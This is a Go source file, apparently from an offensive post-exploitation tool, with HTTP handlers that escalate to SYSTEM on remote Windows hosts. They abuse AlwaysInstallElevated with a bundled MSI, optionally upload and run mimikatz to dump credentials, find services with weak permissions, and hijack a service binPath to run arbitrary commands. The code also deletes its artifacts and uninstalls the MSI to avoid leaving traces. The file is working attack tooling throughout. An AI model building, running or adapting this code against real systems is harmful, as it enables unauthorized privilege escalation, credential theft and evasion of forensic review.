package api

import (
	"aspartame/internal/engine/potato"
	"aspartame/internal/engine/privesc"
	"aspartame/internal/model"
	"context"
	"encoding/base64"
	"encoding/json"
	"io"
	"net/http"
	"regexp"
	"strings"
	"time"
)

var reServiceName = regexp.MustCompile(`^[A-Za-z0-9_.\-$ ]{1,128}$`)

// aieCommandResult 是 AIE 一次性执行的可读结果。
type aieCommandResult struct {
	WhoAmI string
	Output string // 命令自身的输出（bat 里 OutFile 的内容）
	Log    string // msiexec 安装/卸载日志与工具输出
}

// aieCommandSpec 是 AIE 一次性执行的输入。
type aieCommandSpec struct {
	Dir          string
	Command      string
	Mimikatz     []byte // 非空时先把 mimikatz 上传到远端，并以其为命令执行
	MimikatzPath string // 非空时直接复用目标端已有文件（不再上传、不删除）
	Tid          string
}

// runAieCommand 上传内置 MSI 并以 SYSTEM 执行一条命令：
// 安装 → 自定义动作运行 bat → 读取 whoami/命令输出 → 卸载并清理。
func (s *Server) runAieCommand(ctx context.Context, card *model.Card, env potato.Env, spec aieCommandSpec) (aieCommandResult, string) {
	asset, err := potato.EnsureAieMSI(s.opts.DataDir)
	if err != nil {
		return aieCommandResult{}, err.Error()
	}
	data := asset.Data
	if len(data) == 0 {
		data, err = readLocalFile(asset.Path)
		if err != nil {
			return aieCommandResult{}, "读取本地 MSI 失败: " + err.Error()
		}
	}
	dir, err := s.potatoPrepareDir(ctx, card, potatoDirCandidates(spec.Dir, card, env))
	if err != nil {
		return aieCommandResult{}, err.Error()
	}

	id := randomHex(6)
	msiPath := privesc.RemoteJoin(dir, "ma_"+id+".msi")
	batPath := privesc.RemoteJoin(dir, "mb_"+id+".bat")
	whoFile := privesc.RemoteJoin(dir, "mw_"+id+".txt")
	outFile := privesc.RemoteJoin(dir, "mo_"+id+".txt")
	exitFile := privesc.RemoteJoin(dir, "mx_"+id+".txt")
	installLog := privesc.RemoteJoin(dir, "mi_"+id+".txt")
	uninstallLog := privesc.RemoteJoin(dir, "mn_"+id+".txt")
	defer s.potatoDelete(ctx, card, msiPath, batPath, whoFile, outFile, exitFile, installLog, uninstallLog)

	if res := s.potatoUpload(ctx, card, msiPath, data, spec.Tid); !res.Success {
		return aieCommandResult{}, "上传 MSI 失败: " + res.Message
	}
	command := spec.Command
	if strings.TrimSpace(spec.MimikatzPath) != "" {
		command = potato.MimikatzCommand(winPath(spec.MimikatzPath))
	} else if len(spec.Mimikatz) > 0 {
		mkPath := privesc.RemoteJoin(dir, "mm_"+id+".exe")
		defer s.potatoDelete(ctx, card, mkPath)
		if res := s.potatoUpload(ctx, card, mkPath, spec.Mimikatz, spec.Tid); !res.Success {
			return aieCommandResult{}, "上传 mimikatz 失败: " + res.Message
		}
		command = potato.MimikatzCommand(winPath(mkPath))
	}
	batch := potato.BuildExecBatch(potato.ExecBatch{
		WhoFile: winPath(whoFile), OutFile: winPath(outFile), ExitFile: winPath(exitFile),
		Command: command, GrantUser: env.User,
	})
	if res := s.potatoUpload(ctx, card, batPath, batch, spec.Tid); !res.Success {
		return aieCommandResult{}, "上传执行脚本失败: " + res.Message
	}

	msiexec := winPath(privesc.RemoteJoin(env.SystemRoot, "System32/msiexec.exe"))
	// 上一次异常退出可能残留同 ProductCode 的安装，先静默卸载再全新安装，
	// 否则 msiexec 会进入维护模式而不再执行自定义动作。
	_, _ = s.potatoRunTool(ctx, card, potato.AieUninstallCommand(msiexec, winPath(msiPath)), uninstallLog, 90*time.Second)
	toolOut, runErr := s.potatoRunTool(ctx, card,
		potato.AieInstallCommand(msiexec, winPath(msiPath), winPath(batPath)), installLog, 180*time.Second)

	who, _ := s.potatoWaitNonEmpty(ctx, card, whoFile, 40*time.Second)
	cmdOut, _ := s.potatoWaitText(ctx, card, outFile, potatoExecWait)
	// 无论成功与否都卸载，避免在目标上留下产品注册信息和 helper。
	_, _ = s.potatoRunTool(ctx, card, potato.AieUninstallCommand(msiexec, winPath(msiPath)), uninstallLog, 90*time.Second)

	return aieCommandResult{
		WhoAmI: strings.TrimSpace(who),
		Output: strings.TrimSpace(cmdOut),
		Log:    strings.TrimSpace(joinOutput(toolOut, runErr)),
	}, ""
}

// handlePotatoAIERun 处理 POST /api/potato/aie/run：
// 通过 AlwaysInstallElevated 用内置 MSI 以 SYSTEM 执行一条命令。
func (s *Server) handlePotatoAIERun(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		methodNotAllowed(w, http.MethodPost)
		return
	}
	if !s.toolReady(w) {
		return
	}
	var req struct {
		Name    string `json:"name"`
		Dir     string `json:"dir"`
		Command string `json:"command"`
	}
	if err := json.NewDecoder(io.LimitReader(r.Body, 1<<20)).Decode(&req); err != nil {
		writeError(w, http.StatusBadRequest, "bad_json", "请求体不是合法 JSON")
		return
	}
	if strings.TrimSpace(req.Name) == "" {
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": "缺少 name 参数"})
		return
	}
	if len(req.Dir) > 4096 || len(req.Command) > 8192 {
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": "目录或命令过长"})
		return
	}
	card := s.cardByName(w, r, req.Name)
	if card == nil {
		return
	}
	tid := transferID(r)
	ctx, cancel := context.WithTimeout(context.Background(), 8*time.Minute)
	defer cancel()

	env := potato.Detect(ctx, s.toolRunner(card, 15*time.Second), s.ensureCardOS(ctx, card))
	if !env.Windows {
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": "目标不是 Windows"})
		return
	}
	if !env.AlwaysInstallElevated {
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": "AlwaysInstallElevated 未开启（HKLM 与 HKCU 都需要为 1）"})
		return
	}

	res, errMsg := s.runAieCommand(ctx, card, env, aieCommandSpec{Dir: req.Dir, Command: req.Command, Tid: tid})
	if errMsg != "" {
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": errMsg})
		return
	}
	who := res.WhoAmI
	success := potato.IsSystemUser(who)
	message := "命令已以 SYSTEM 执行"
	if !success {
		if who == "" {
			message = "执行失败：未读到 whoami 输出（检查 MSI 安装日志）"
		} else {
			message = "执行失败，whoami: " + clipText(who, 200)
		}
	}
	output := joinOutput(res.Log, res.Output)

	writeJSON(w, http.StatusOK, map[string]any{
		"success": success, "message": message, "whoami": who,
		"output":  strings.TrimSpace(output),
		"windows": env.Windows, "alwaysInstallElevated": env.AlwaysInstallElevated,
	})
}

// handlePotatoServiceScan 处理 POST /api/potato/svc/scan：
// 枚举服务并对 DACL 求值，返回当前用户可修改的服务。
func (s *Server) handlePotatoServiceScan(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		methodNotAllowed(w, http.MethodPost)
		return
	}
	if !s.toolReady(w) {
		return
	}
	var req struct {
		Name string `json:"name"`
	}
	if err := json.NewDecoder(io.LimitReader(r.Body, 1<<20)).Decode(&req); err != nil {
		writeError(w, http.StatusBadRequest, "bad_json", "请求体不是合法 JSON")
		return
	}
	card := s.cardByName(w, r, req.Name)
	if card == nil {
		return
	}
	tid := transferID(r)
	ctx, cancel := context.WithTimeout(context.Background(), 6*time.Minute)
	defer cancel()

	env := potato.Detect(ctx, s.toolRunner(card, 15*time.Second), s.ensureCardOS(ctx, card))
	if !env.Windows {
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": "目标不是 Windows"})
		return
	}
	dir, err := s.potatoPrepareDir(ctx, card, potatoDirCandidates("", card, env))
	if err != nil {
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": err.Error()})
		return
	}

	id := randomHex(6)
	psPath := privesc.RemoteJoin(dir, "sn_"+id+".ps1")
	reportFile := privesc.RemoteJoin(dir, "sr_"+id+".txt")
	engineLog := privesc.RemoteJoin(dir, "se_"+id+".txt")
	defer s.potatoDelete(ctx, card, psPath, reportFile, engineLog)

	script := potato.BuildServiceScanScript(winPath(reportFile))
	if res := s.potatoUpload(ctx, card, psPath, script, tid); !res.Success {
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": "上传扫描脚本失败: " + res.Message})
		return
	}
	psExe := winPath(privesc.RemoteJoin(env.SystemRoot, "System32/WindowsPowerShell/v1.0/powershell.exe"))
	cmdLine := potato.QuoteWin(psExe) + " -NoProfile -NonInteractive -ExecutionPolicy Bypass -File " + potato.QuoteWin(winPath(psPath))
	toolOut, runErr := s.potatoRunTool(ctx, card, cmdLine, engineLog, 210*time.Second)

	report, _ := s.potatoWaitText(ctx, card, reportFile, 30*time.Second)
	rep := potato.ParseServiceReport(report)
	candidates := potato.ServiceCandidates(rep)
	if report == "" && len(candidates) == 0 {
		msg := "服务扫描没有结果：目标可能缺少 PowerShell/WMI 或被拦截"
		if runErr != "" {
			msg += "（" + clipText(runErr, 200) + "）"
		}
		writeJSON(w, http.StatusOK, map[string]any{
			"success": false, "message": msg, "services": []any{},
			"output": strings.TrimSpace(toolOut),
		})
		return
	}
	message := "扫描完成"
	if len(candidates) == 0 {
		message = "没有找到当前用户可修改 binPath 的服务"
	}
	writeJSON(w, http.StatusOK, map[string]any{
		"success": true, "message": message, "userSid": rep.UserSID,
		"services": candidates, "output": strings.TrimSpace(toolOut),
	})
}

// handlePotatoServiceRun 处理 POST /api/potato/svc/run：
// 临时把服务 binPath 改为 cmd 执行命令，随后恢复并重启服务。
func (s *Server) handlePotatoServiceRun(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		methodNotAllowed(w, http.MethodPost)
		return
	}
	if !s.toolReady(w) {
		return
	}
	var req struct {
		Name    string `json:"name"`
		Service string `json:"service"`
		Command string `json:"command"`
		Dir     string `json:"dir"`
	}
	if err := json.NewDecoder(io.LimitReader(r.Body, 1<<20)).Decode(&req); err != nil {
		writeError(w, http.StatusBadRequest, "bad_json", "请求体不是合法 JSON")
		return
	}
	svc := strings.TrimSpace(req.Service)
	if svc == "" || !reServiceName.MatchString(svc) {
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": "服务名不合法"})
		return
	}
	if len(req.Dir) > 4096 || len(req.Command) > 8192 {
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": "目录或命令过长"})
		return
	}
	card := s.cardByName(w, r, req.Name)
	if card == nil {
		return
	}
	tid := transferID(r)
	ctx, cancel := context.WithTimeout(context.Background(), 8*time.Minute)
	defer cancel()

	env := potato.Detect(ctx, s.toolRunner(card, 15*time.Second), s.ensureCardOS(ctx, card))
	if !env.Windows {
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": "目标不是 Windows"})
		return
	}
	dir, err := s.potatoPrepareDir(ctx, card, potatoDirCandidates(req.Dir, card, env))
	if err != nil {
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": err.Error()})
		return
	}

	id := randomHex(6)
	batPath := privesc.RemoteJoin(dir, "cb_"+id+".bat")
	psPath := privesc.RemoteJoin(dir, "cp_"+id+".ps1")
	whoFile := privesc.RemoteJoin(dir, "cw_"+id+".txt")
	outFile := privesc.RemoteJoin(dir, "co_"+id+".txt")
	exitFile := privesc.RemoteJoin(dir, "cx_"+id+".txt")
	origFile := privesc.RemoteJoin(dir, "cg_"+id+".txt")
	doneFile := privesc.RemoteJoin(dir, "cd_"+id+".txt")
	psLog := privesc.RemoteJoin(dir, "cl_"+id+".txt")
	engineLog := privesc.RemoteJoin(dir, "ce_"+id+".txt")
	defer s.potatoDelete(ctx, card, batPath, psPath, whoFile, outFile, exitFile, origFile, doneFile, psLog, engineLog)

	batch := potato.BuildExecBatch(potato.ExecBatch{
		WhoFile: winPath(whoFile), OutFile: winPath(outFile), ExitFile: winPath(exitFile),
		Command: req.Command, GrantUser: env.User,
	})
	if res := s.potatoUpload(ctx, card, batPath, batch, tid); !res.Success {
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": "上传执行脚本失败: " + res.Message})
		return
	}
	script := potato.BuildServiceRunScript(potato.ServiceRunSpec{
		Service: svc, BatPath: winPath(batPath), WhoFile: winPath(whoFile), ExitFile: winPath(exitFile),
		OriginalFile: winPath(origFile), DoneFile: winPath(doneFile), LogFile: winPath(psLog),
	})
	if res := s.potatoUpload(ctx, card, psPath, script, tid); !res.Success {
		writeJSON(w, http.StatusOK, map[string]any{"success": false, "message": "上传利用脚本失败: " + res.Message})
		return
	}

	psExe := winPath(privesc.RemoteJoin(env.SystemRoot, "System32/WindowsPowerShell/v1.0/powershell.exe"))
	cmdLine := potato.QuoteWin(psExe) + " -NoProfile -NonInteractive -ExecutionPolicy Bypass -File " + potato.QuoteWin(winPath(psPath))
	toolOut, runErr := s.potatoRunTool(ctx, card, cmdLine, engineLog, 260*time.Second)

	who, _ := s.potatoWaitNonEmpty(ctx, card, whoFile, 45*time.Second)
	cmdOut, _ := s.potatoWaitText(ctx, card, outFile, potatoExecWait)
	orig, _ := s.potatoWaitText(ctx, card, origFile, 5*time.Second)
	orig = decodeB64Text(orig)
	_, restored := s.potatoWaitText(ctx, card, doneFile, 10*time.Second)
	psLogText := s.potatoReadText(ctx, card, psLog)

	who = strings.TrimSpace(who)
	success := potato.IsSystemUser(who)
	message := "命令已以 SYSTEM 执行"
	if !success {
		if who == "" {
			message = "服务执行没有产生 whoami 输出，请检查 PowerShell 日志"
		} else {
			message = "命令已执行，但服务身份不是 SYSTEM：" + clipText(who, 200)
		}
	}
	if runErr != "" {
		message = joinWarnings(message, "PowerShell: "+clipText(runErr, 200))
	}
	if !restored {
		message = joinWarnings(message, "未读到恢复完成标记，请检查服务 binPath（原值: "+strings.TrimSpace(orig)+"）")
	}
	output := joinOutput(joinOutput(toolOut, psLogText), cmdOut)
	writeJSON(w, http.StatusOK, map[string]any{
		"success": success, "message": message, "whoami": who,
		"output": strings.TrimSpace(output), "service": svc,
		"originalBinPath": strings.TrimSpace(orig), "restored": restored,
	})
}

// decodeB64Text 解出脚本以 base64 回写的文本；解不开时原样返回。
func decodeB64Text(s string) string {
	s = strings.TrimSpace(s)
	if s == "" {
		return ""
	}
	if b, err := base64.StdEncoding.DecodeString(s); err == nil {
		return string(b)
	}
	return s
}
